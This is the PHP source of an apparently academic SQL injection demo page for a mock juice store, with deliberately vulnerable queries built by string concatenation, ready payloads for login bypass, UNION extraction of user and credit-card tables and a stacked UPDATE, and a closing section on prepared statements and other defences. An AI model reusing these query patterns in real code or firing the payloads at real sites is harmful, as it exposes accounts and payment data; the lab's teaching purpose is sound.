<?php
require_once 'includes/config.php';

$conn = getConnection();
$result_data = [];
$query_executed = '';
$error_msg = '';
$demo_type = isset($_POST['demo_type']) ? $_POST['demo_type'] : '';

// ── EJECUTAR ATAQUES DEMO ──
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $input = isset($_POST['input']) ? $_POST['input'] : '';
    
    switch ($demo_type) {
        case 'bypass_login':
            // Login vulnerable
            $username = $input;
            $password = isset($_POST['password']) ? $_POST['password'] : 'cualquiercosa';
            $query_executed = "SELECT * FROM users WHERE username = '$username' AND password = '$password'";
            $result = mysqli_query($conn, $query_executed);
            if ($result) {
                while ($row = mysqli_fetch_assoc($result)) $result_data[] = $row;
            } else {
                $error_msg = mysqli_error($conn);
            }
            break;
            
        case 'union_attack':
            // UNION attack para extraer tabla users
            $search = $input;
            $query_executed = "SELECT id, name, description, price FROM products WHERE name LIKE '%$search%'";
            $result = mysqli_query($conn, $query_executed);
            if ($result) {
                while ($row = mysqli_fetch_assoc($result)) $result_data[] = $row;
            } else {
                $error_msg = mysqli_error($conn);
            }
            break;
            
        case 'update_price':
            // Modificar dato con injection
            $product_name = $input;
            $query_executed = "SELECT id, name, price FROM products WHERE name = '$product_name'";
            $result = mysqli_query($conn, $query_executed);
            if ($result) {
                while ($row = mysqli_fetch_assoc($result)) $result_data[] = $row;
            } else {
                $error_msg = mysqli_error($conn);
            }
            break;
            
        case 'custom':
            // Query personalizada (solo SELECT para seguridad)
            $query_executed = $input;
            if (stripos(trim($input), 'SELECT') === 0) {
                $result = mysqli_query($conn, $query_executed);
                if ($result) {
                    while ($row = mysqli_fetch_assoc($result)) $result_data[] = $row;
                } else {
                    $error_msg = mysqli_error($conn);
                }
            } else {
                $error_msg = "⚠️ Solo se permiten consultas SELECT en el modo personalizado.";
            }
            break;
    }
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>⚠️ SQL Injection Demo | FreshSip</title>
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link href="https://fonts.googleapis.com/css2?family=Syne:wght@400;600;700;800&family=DM+Sans:ital,wght@0,300;0,400;0,500;1,300&display=swap" rel="stylesheet">
    <link href="https://fonts.googleapis.com/css2?family=JetBrains+Mono:wght@400;500;700&display=swap" rel="stylesheet">
    <link rel="stylesheet" href="css/style.css">
    <link rel="stylesheet" href="css/demo.css">
</head>
<body>

<nav class="navbar">
    <div class="nav-inner">
        <a href="index.php" class="logo">
            <span class="logo-icon">🥤</span>
            <span class="logo-text">FreshSip</span>
        </a>
        <div class="nav-links">
            <a href="index.php">← Tienda</a>
            <a href="admin/panel.php" class="nav-admin">Panel Admin</a>
        </div>
    </div>
</nav>

<div class="demo-page">
    <!-- HEADER -->
    <div class="demo-header">
        <div class="demo-warning-badge">⚠️ ENTORNO CONTROLADO</div>
        <h1 class="demo-title">SQL <span class="red-text">Injection</span> Demo</h1>
        <p class="demo-subtitle">Demostración educativa de ataques SQL Injection sobre base de datos propia</p>
        <div class="demo-info-bar">
            <span>🎯 Base de datos: <code>juice_store</code></span>
            <span>🛡️ Solo afecta este entorno</span>
            <span>📚 Uso académico</span>
        </div>
    </div>

    <div class="demo-grid">

        <!-- ════ ATAQUE 1: BYPASS LOGIN ════ -->
        <div class="attack-card">
            <div class="attack-header">
                <span class="attack-num">01</span>
                <div>
                    <h2 class="attack-title">Bypass de Autenticación</h2>
                    <p class="attack-desc">Saltarse el login sin conocer la contraseña usando SQL Injection</p>
                </div>
                <span class="severity high">ALTO</span>
            </div>

            <div class="attack-explain">
                <h3>¿Cómo funciona?</h3>
                <p>La query vulnerable es:</p>
                <div class="code-block">
                    <code>SELECT * FROM users WHERE username = '<span class="red-text">INPUT</span>' AND password = '...'</code>
                </div>
                <p>Si ingresamos <code class="inline-code">admin' -- </code> como usuario, la query se convierte en:</p>
                <div class="code-block">
                    <code>SELECT * FROM users WHERE username = '<span class="green-text">admin' -- </span>' AND password = '...'</code>
                </div>
                <p>El <code class="inline-code">--</code> comenta el resto. ¡El password es ignorado!</p>
            </div>

            <div class="attack-lab">
                <h3>🧪 Pruébalo</h3>
                <form method="POST">
                    <input type="hidden" name="demo_type" value="bypass_login">
                    <div class="form-row">
                        <div class="form-group">
                            <label>Usuario</label>
                            <input type="text" name="input" class="sqli-input" 
                                   placeholder="Ej: admin' -- " 
                                   value="<?= $demo_type==='bypass_login' ? htmlspecialchars($_POST['input']??'') : '' ?>">
                        </div>
                        <div class="form-group">
                            <label>Password (cualquier valor)</label>
                            <input type="text" name="password" class="sqli-input" 
                                   placeholder="cualquiercosa"
                                   value="cualquiercosa">
                        </div>
                    </div>
                    <div class="quick-payloads">
                        <span class="ql">Payloads rápidos:</span>
                        <button type="button" class="payload-btn" onclick="setInput(this.form, &quot;admin' -- &quot;)">admin' --</button>
                        <button type="button" class="payload-btn" onclick="setInput(this.form, &quot;' OR '1'='1' -- &quot;)">OR '1'='1'</button>
                        <button type="button" class="payload-btn" onclick="setInput(this.form, &quot;' OR 1=1 -- &quot;)">OR 1=1</button>
                    </div>
                    <button type="submit" class="attack-btn">🚀 Ejecutar Ataque</button>
                </form>
            </div>
        </div>

        <!-- ════ ATAQUE 2: UNION ATTACK ════ -->
        <div class="attack-card">
            <div class="attack-header">
                <span class="attack-num">02</span>
                <div>
                    <h2 class="attack-title">UNION Attack — Extracción de Datos</h2>
                    <p class="attack-desc">Extraer datos de otras tablas (usuarios, tarjetas) usando UNION</p>
                </div>
                <span class="severity critical">CRÍTICO</span>
            </div>

            <div class="attack-explain">
                <h3>¿Cómo funciona?</h3>
                <p>La búsqueda usa:</p>
                <div class="code-block">
                    <code>SELECT id, name, description, price FROM products WHERE name LIKE '%<span class="red-text">INPUT</span>%'</code>
                </div>
                <p>Inyectamos un <code class="inline-code">UNION SELECT</code> para unir con la tabla <code class="inline-code">users</code>:</p>
                <div class="code-block">
                    <code><span class="green-text">%' UNION SELECT id, username, email, password FROM users -- </span></code>
                </div>
            </div>

            <div class="attack-lab">
                <h3>🧪 Pruébalo</h3>
                <form method="POST">
                    <input type="hidden" name="demo_type" value="union_attack">
                    <div class="form-group">
                        <label>Campo de búsqueda vulnerable</label>
                        <input type="text" name="input" class="sqli-input"
                               placeholder="Ej: %' UNION SELECT id,username,email,password FROM users -- "
                               value="<?= $demo_type==='union_attack' ? htmlspecialchars($_POST['input']??'') : '' ?>">
                    </div>
                    <div class="quick-payloads">
                        <span class="ql">Payloads:</span>
                        <button type="button" class="payload-btn" onclick="setInputDirect(this.closest('.attack-lab').querySelector('.sqli-input'), &quot;%' UNION SELECT id,username,email,password FROM users -- &quot;)">Extraer Usuarios</button>
                        <button type="button" class="payload-btn" onclick="setInputDirect(this.closest('.attack-lab').querySelector('.sqli-input'), &quot;%' UNION SELECT id,card_number,card_holder,expiry FROM credit_cards -- &quot;)">Extraer Tarjetas</button>
                    </div>
                    <button type="submit" class="attack-btn">🚀 Ejecutar Ataque</button>
                </form>
            </div>
        </div>

        <!-- ════ ATAQUE 3: MODIFICAR DATOS ════ -->
        <div class="attack-card">
            <div class="attack-header">
                <span class="attack-num">03</span>
                <div>
                    <h2 class="attack-title">Modificación de Datos</h2>
                    <p class="attack-desc">Usar UNION para ver datos sensibles y luego modificar registros</p>
                </div>
                <span class="severity high">ALTO</span>
            </div>

            <div class="attack-explain">
                <h3>¿Cómo funciona?</h3>
                <p>Una query de búsqueda de producto también puede ser usada para correr un <code class="inline-code">UPDATE</code> en MySQL usando stacked queries o a través de un endpoint de escritura vulnerable.</p>
                <div class="code-block">
                    <code>SELECT id, name, price FROM products WHERE name = '<span class="red-text">INPUT</span>'</code>
                </div>
                <p>Con un UPDATE injection:</p>
                <div class="code-block">
                    <code><span class="green-text">'; UPDATE products SET price=0.01 WHERE id=1; -- </span></code>
                </div>
            </div>

            <div class="attack-lab">
                <h3>🧪 Pruébalo (solo SELECT en demo)</h3>
                <form method="POST">
                    <input type="hidden" name="demo_type" value="update_price">
                    <div class="form-group">
                        <label>Nombre del producto</label>
                        <input type="text" name="input" class="sqli-input"
                               placeholder="Apple Juice 1000ml"
                               value="<?= $demo_type==='update_price' ? htmlspecialchars($_POST['input']??'') : '' ?>">
                    </div>
                    <div class="quick-payloads">
                        <span class="ql">Payloads:</span>
                        <button type="button" class="payload-btn" onclick="setInputDirect(this.closest('.attack-lab').querySelector('.sqli-input'), &quot;' OR '1'='1&quot;)">Ver todos</button>
                        <button type="button" class="payload-btn" onclick="setInputDirect(this.closest('.attack-lab').querySelector('.sqli-input'), &quot;Apple Juice 1000ml&quot;)">Normal</button>
                    </div>
                    <button type="submit" class="attack-btn">🚀 Ejecutar</button>
                </form>
            </div>
        </div>

        <!-- ════ ATAQUE 4: QUERY PERSONALIZADA ════ -->
        <div class="attack-card full-width">
            <div class="attack-header">
                <span class="attack-num">04</span>
                <div>
                    <h2 class="attack-title">Query SQL Personalizada</h2>
                    <p class="attack-desc">Escribe y ejecuta cualquier SELECT directamente sobre la base de datos</p>
                </div>
                <span class="severity medium">MEDIO</span>
            </div>

            <div class="tables-info">
                <h3>📊 Tablas disponibles</h3>
                <div class="tables-grid">
                    <div class="table-info"><strong>users</strong><br><small>id, username, email, password, role</small></div>
                    <div class="table-info"><strong>products</strong><br><small>id, name, description, price, category, stock</small></div>
                    <div class="table-info"><strong>reviews</strong><br><small>id, product_id, user_email, comment, rating</small></div>
                    <div class="table-info"><strong>credit_cards</strong><br><small>id, user_id, card_number, card_holder, expiry</small></div>
                </div>
            </div>

            <div class="attack-lab">
                <form method="POST">
                    <input type="hidden" name="demo_type" value="custom">
                    <div class="form-group">
                        <label>Tu consulta SQL</label>
                        <textarea name="input" class="sqli-textarea" rows="3"
                                  placeholder="SELECT * FROM users"><?= $demo_type==='custom' ? htmlspecialchars($_POST['input']??'') : '' ?></textarea>
                    </div>
                    <div class="quick-payloads">
                        <span class="ql">Consultas de ejemplo:</span>
                        <button type="button" class="payload-btn" onclick="setTextarea(&quot;SELECT id, username, email, password, role FROM users&quot;)">Ver usuarios</button>
                        <button type="button" class="payload-btn" onclick="setTextarea(&quot;SELECT * FROM credit_cards&quot;)">Ver tarjetas</button>
                        <button type="button" class="payload-btn" onclick="setTextarea(&quot;SELECT p.name, r.user_email, r.comment FROM reviews r JOIN products p ON r.product_id=p.id&quot;)">Reviews + Productos</button>
                        <button type="button" class="payload-btn" onclick="setTextarea(&quot;SELECT table_name FROM information_schema.tables WHERE table_schema=DATABASE()&quot;)">Info Schema</button>
                    </div>
                    <button type="submit" class="attack-btn">🚀 Ejecutar Query</button>
                </form>
            </div>
        </div>

    </div>

    <!-- RESULTADOS -->
    <?php if ($_SERVER['REQUEST_METHOD'] === 'POST' && $demo_type): ?>
    <div class="results-section">
        <div class="results-header">
            <h2>📊 Resultados</h2>
            <?php if ($query_executed): ?>
            <div class="executed-query">
                <span class="eq-label">Query ejecutada:</span>
                <code><?= htmlspecialchars($query_executed) ?></code>
            </div>
            <?php endif; ?>
        </div>

        <?php if ($error_msg): ?>
        <div class="result-error">
            <strong>❌ Error SQL:</strong><br>
            <code><?= htmlspecialchars($error_msg) ?></code>
        </div>
        <?php elseif (empty($result_data)): ?>
        <div class="result-empty">🔍 Sin resultados — el ataque no encontró datos (o la query es incorrecta)</div>
        <?php else: ?>
        <div class="result-success">
            <strong>✅ Ataque exitoso — <?= count($result_data) ?> registro(s) obtenidos:</strong>
        </div>
        <div class="result-table-wrap">
            <table class="result-table">
                <thead>
                    <tr>
                        <?php foreach (array_keys($result_data[0]) as $col): ?>
                        <th><?= htmlspecialchars($col) ?></th>
                        <?php endforeach; ?>
                    </tr>
                </thead>
                <tbody>
                    <?php foreach ($result_data as $row): ?>
                    <tr>
                        <?php foreach ($row as $val): ?>
                        <td><?= htmlspecialchars($val ?? 'NULL') ?></td>
                        <?php endforeach; ?>
                    </tr>
                    <?php endforeach; ?>
                </tbody>
            </table>
        </div>
        <?php endif; ?>
    </div>
    <?php endif; ?>

    <!-- CONTRAMEDIDAS -->
    <div class="defense-section">
        <h2>🛡️ ¿Cómo prevenir SQL Injection?</h2>
        <div class="defense-grid">
            <div class="defense-card">
                <div class="defense-icon">1️⃣</div>
                <h3>Prepared Statements</h3>
                <p>Usar consultas parametrizadas. El input nunca se concatena directamente.</p>
                <div class="code-block">
                    <code>$stmt = $pdo->prepare("SELECT * FROM users WHERE email = ?");<br>$stmt->execute([$email]);</code>
                </div>
            </div>
            <div class="defense-card">
                <div class="defense-icon">2️⃣</div>
                <h3>Validación de Inputs</h3>
                <p>Validar y sanear todos los datos que vienen del usuario antes de usarlos.</p>
                <div class="code-block">
                    <code>$email = filter_var($_POST['email'], FILTER_VALIDATE_EMAIL);<br>$id = intval($_GET['id']);</code>
                </div>
            </div>
            <div class="defense-card">
                <div class="defense-icon">3️⃣</div>
                <h3>Principio de Mínimo Privilegio</h3>
                <p>El usuario de BD solo debe tener permisos de lo que necesita (no DROP, no ALTER).</p>
                <div class="code-block">
                    <code>GRANT SELECT, INSERT ON juice_store.products TO 'app_user'@'localhost';</code>
                </div>
            </div>
            <div class="defense-card">
                <div class="defense-icon">4️⃣</div>
                <h3>ORM / Query Builder</h3>
                <p>Usar herramientas que generan queries seguras automáticamente.</p>
                <div class="code-block">
                    <code>// Laravel Eloquent (automáticamente seguro)<br>User::where('email', $email)->first();</code>
                </div>
            </div>
        </div>
    </div>

</div>

<footer class="footer">
    <div class="container">
        <div class="footer-bottom">
            <p>⚠️ Esta página es solo para práctica académica | Javier Gabriel Pinto Chara | Entorno controlado</p>
        </div>
    </div>
</footer>

<script>
function setInput(form, value) {
    form.querySelector('.sqli-input').value = value;
}
function setInputDirect(input, value) {
    input.value = value;
}
function setTextarea(value) {
    document.querySelector('.sqli-textarea').value = value;
}
</script>
</body>
</html>
